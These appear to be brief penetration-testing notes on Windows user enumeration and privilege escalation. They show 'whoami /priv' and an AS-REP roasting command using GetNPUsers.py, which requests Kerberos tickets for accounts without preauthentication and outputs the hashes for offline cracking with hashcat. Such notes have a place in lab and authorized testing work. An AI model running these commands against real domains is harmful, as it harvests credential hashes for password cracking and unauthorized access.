
**User Enumeration**
```
whoami /priv
```
- Shows the privileges the user current user has on the system. 


```
# Trying to get elevated privileges on a windows box. 

we check for users with the setting “Do not require Kerberos preauthentication” enabled can have their TGT requested without a password, allowing us to crack their password offline.

GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip target.com -format hashcat

```
